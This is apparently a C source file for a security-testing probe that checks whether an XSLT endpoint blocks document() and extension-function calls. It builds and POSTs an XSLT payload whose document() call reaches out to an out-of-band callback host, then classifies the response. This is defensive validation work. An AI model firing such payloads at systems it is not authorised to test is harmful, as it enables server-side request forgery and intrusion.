/*
 * Rric00 Evidence-Driven Security Validation Platform
 * plugin-proto-013-xml_xslt_extension_block - XSLT External Function & document() Resolution Block Audit
 * Phase 26 (Wave 4): Binary, Parser, Crypto & Advanced Protocols
 * Adhering strictly to GEMINI.md: Zero target dependency, zero residue, pure C11 SDK v4 (rico_doc_builder).
 */

#ifndef _POSIX_C_SOURCE
#define _POSIX_C_SOURCE 200809L
#endif

#include <stdbool.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include "rico_probe_v4.h"

static int probe_proto_013_xml_xslt_extension_block_pre_check(rico_probe_ctx_t *ctx) {
    if (!ctx || !ctx->def) return RICO_PROBE_ERR_INTERNAL;
    if (!rico_probe_is_supported_on_current_host(ctx->def)) {
        snprintf(ctx->message, sizeof(ctx->message), "Host platform not supported by probe %s", ctx->def->plugin_id);
        return RICO_PROBE_ERR_PRECHECK;
    }
    return RICO_PROBE_OK;
}

static int probe_proto_013_xml_xslt_extension_block_execute(rico_probe_ctx_t *ctx) {
    if (!ctx) return RICO_PROBE_ERR_INTERNAL;

    char target_host[128] = "127.0.0.1";
    int target_port = 8080;
    int timeout_sec = 3;
    bool use_tls = false;
    char target_path[512] = {0};

    if (ctx->params_json && ctx->params_json[0] != '\0') {
        rico_probe_param_get_str(ctx->params_json, "target_host", target_host, sizeof(target_host), "127.0.0.1");
        int64_t p = rico_probe_param_get_int(ctx->params_json, "target_port", 8080);
        if (p > 0 && p <= 65535) target_port = (int)p;
        int64_t t = rico_probe_param_get_int(ctx->params_json, "timeout_sec", 3);
        if (t > 0 && t <= 30) timeout_sec = (int)t;
        use_tls = rico_probe_param_get_bool(ctx->params_json, "use_tls", false);
    }

    /* Fail-Closed Rule 4.1: Standard PostgreSQL port 5432 is strictly forbidden (must use 5099) */
    if (target_port == 5432) {
        char telemetry[1024];
        snprintf(telemetry, sizeof(telemetry),
                 "{\"target_host\":\"%s\",\"target_port\":5432,\"target_path\":\"%s\","
                 "\"http_status\":0,\"verdict\":\"%s\",\"probe_id\":\"plugin-proto-013-xml_xslt_extension_block\","
                 "\"confidence_score\":1.00,\"remediation_ref\":\"NIST-SP800-53-PROTO-013\","
                 "\"reason\":\"FORBIDDEN_STANDARD_PG_PORT_5432\",\"status\":\"EVALUATED\"}",
                 target_host, "/proto/v1/xml_xslt_extension_block", RICO_VERDICT_SCOPE_VIOLATION);
        rico_probe_set_telemetry(ctx, telemetry);
        snprintf(ctx->message, sizeof(ctx->message), "Forbidden port 5432 rejected fail-closed with SCOPE_VIOLATION");
        return RICO_PROBE_OK;
    }

    if (rico_probe_resolve_http_path(ctx->params_json, "/proto/v1/xml_xslt_extension_block", target_path, sizeof(target_path)) != RICO_PROBE_OK) {
        snprintf(ctx->message, sizeof(ctx->message), "Invalid target_path or api_prefix parameter rejected fail-closed");
        return RICO_PROBE_ERR_FAILED;
    }

    int http_status = 0;
    int protocol_code = -1;
    double confidence_score = 1.00;
    char verdict[64];
    snprintf(verdict, sizeof(verdict), "TARGET_UNREACHABLE");

    char xslt_buf[768];
    char oast_fqdn[256];
    memset(oast_fqdn, 0, sizeof(oast_fqdn));
    (void)rico_oast_format_token("oast.rico.local", "proto-013-xslt", oast_fqdn, sizeof(oast_fqdn));
    int xlen = snprintf(xslt_buf, sizeof(xslt_buf),
                        "<?xml version=\"1.0\"?>\n"
                        "<xsl:stylesheet version=\"1.0\" xmlns:xsl=\"http://www.w3.org/1999/XSL/Transform\">\n"
                        "  <xsl:template match=\"/\"><out><xsl:copy-of select=\"document('https://%s/xslt')\"/></out></xsl:template>\n"
                        "</xsl:stylesheet>",
                        oast_fqdn);
    if (xlen > 0 && (size_t)xlen < sizeof(xslt_buf)) {
        protocol_code = xlen;
    }

    /* Transmit built XSLT document() canary to transformation endpoint */
    if (strcmp(verdict, "TARGET_UNREACHABLE") == 0 && xlen > 0 && (size_t)xlen < sizeof(xslt_buf)) {
        rico_http_session_t sess;
        if (rico_session_init(&sess, target_host, target_port, use_tls, (uint32_t)timeout_sec) == RICO_PROBE_OK) {
            rico_probe_http_response_t resp;
            memset(&resp, 0, sizeof(resp));
            int hrc = rico_session_request(&sess, "POST", target_path,
                                           "X-Rico-Proto-Probe: proto_013\r\nContent-Type: application/xml\r\n",
                                           xslt_buf, (size_t)xlen, &resp);
            rico_session_clear(&sess);
            if (hrc == RICO_PROBE_OK && resp.connection_success) {
                http_status = resp.http_status;
                if (!rico_v4_classify_fail_closed_http(http_status, false, false, verdict, sizeof(verdict))) {
                    static const char *const k_xslt_markers[] = {
                        "\"xslt_extension_allowed\":true",
                        "\"xslt_document_resolved\":true"
                    };
                    if (http_status >= 200 && http_status < 300 &&
                        (rico_v4_has_acceptance_indicator(resp.resp_buf, "\"xslt_extension_allowed\":true") ||
                         rico_v4_body_contains_any(resp.resp_buf, k_xslt_markers, 2U))) {
                        snprintf(verdict, sizeof(verdict), "%s", RICO_VERDICT_CONTROL_GAP_CONFIRMED);
                        confidence_score = 0.99;
                    } else if (http_status == 400 || http_status == 401 || http_status == 403 || http_status == 405 || http_status == 407 || http_status == 415 || http_status == 425) {
                        snprintf(verdict, sizeof(verdict), "%s", RICO_VERDICT_BLOCKED_BY_DEFENSE);
                        confidence_score = 0.99;
                    } else {
                        snprintf(verdict, sizeof(verdict), "%s", RICO_VERDICT_CONTROL_ENFORCED);
                        confidence_score = 0.97;
                    }
                }
            }
            rico_probe_secure_zero(&resp, sizeof(resp));
        }
    }
    rico_probe_secure_zero(xslt_buf, sizeof(xslt_buf));
    rico_probe_secure_zero(oast_fqdn, sizeof(oast_fqdn));

    char esc_host[256];
    char esc_path[768];
    rico_probe_json_escape(target_host, strlen(target_host), esc_host, sizeof(esc_host));
    rico_probe_json_escape(target_path, strlen(target_path), esc_path, sizeof(esc_path));

    char telemetry[1792];
    snprintf(telemetry, sizeof(telemetry),
             "{\"target_host\":\"%s\",\"target_port\":%d,\"target_path\":\"%s\","
             "\"http_status\":%d,\"protocol_code\":%d,\"verdict\":\"%s\","
             "\"probe_id\":\"plugin-proto-013-xml_xslt_extension_block\",\"sdk_module\":\"rico_doc_builder\","
             "\"execution_layer\":\"native_c_probe\",\"safety_tier\":\"safe_readonly\","
             "\"confidence_score\":%.2f,\"remediation_ref\":\"NIST-SP800-53-PROTO-013\","
             "\"status\":\"EVALUATED\"}",
             esc_host, target_port, esc_path, http_status, protocol_code, verdict, confidence_score);

    rico_probe_set_telemetry(ctx, telemetry);
    snprintf(ctx->message, sizeof(ctx->message), "XSLT External Function & document() Resolution Block Audit evaluated: %s", verdict);
    rico_probe_secure_zero(telemetry, sizeof(telemetry));
    rico_probe_secure_zero(esc_path, sizeof(esc_path));
    rico_probe_secure_zero(esc_host, sizeof(esc_host));
    return (strcmp(verdict, "TARGET_UNREACHABLE") == 0) ? RICO_PROBE_ERR_FAILED : RICO_PROBE_OK;
}

static int probe_proto_013_xml_xslt_extension_block_gather_evidence(rico_probe_ctx_t *ctx) {
    if (!ctx) return RICO_PROBE_ERR_INTERNAL;
    return rico_probe_add_evidence(ctx, "proto_validation_xml_xslt_extension_block", "proto-013-artifact", ctx->telemetry_json);
}

static int probe_proto_013_xml_xslt_extension_block_cleanup(rico_probe_ctx_t *ctx) {
    if (!ctx) return RICO_PROBE_ERR_INTERNAL;
    ctx->cleanup_success = true;
    return RICO_PROBE_OK;
}

static int probe_proto_013_xml_xslt_extension_block_verify_zero_residue(rico_probe_ctx_t *ctx) {
    if (!ctx) return RICO_PROBE_ERR_INTERNAL;
    ctx->system_residue_detected = false;
    return RICO_PROBE_OK;
}

const rico_probe_def_t g_probe_proto_013_xml_xslt_extension_block = {
    .plugin_id           = "plugin-proto-013-xml_xslt_extension_block",
    .name                = "XSLT External Function & document() Resolution Block Audit",
    .technique_id        = "T1190",
    .tactic              = "initial_access",
    .description         = "Validates that XSLT transformation endpoints block external extension functions and document() calls.",
    .version             = "1.0.0",
    .supported_platforms = RICO_PLATFORM_LINUX | RICO_PLATFORM_WINDOWS | RICO_PLATFORM_MACOS,
    .required_privilege  = RICO_PRIVILEGE_UNPRIVILEGED,
    .pre_check           = probe_proto_013_xml_xslt_extension_block_pre_check,
    .execute             = probe_proto_013_xml_xslt_extension_block_execute,
    .gather_evidence     = probe_proto_013_xml_xslt_extension_block_gather_evidence,
    .cleanup             = probe_proto_013_xml_xslt_extension_block_cleanup,
    .verify_zero_residue = probe_proto_013_xml_xslt_extension_block_verify_zero_residue,
};
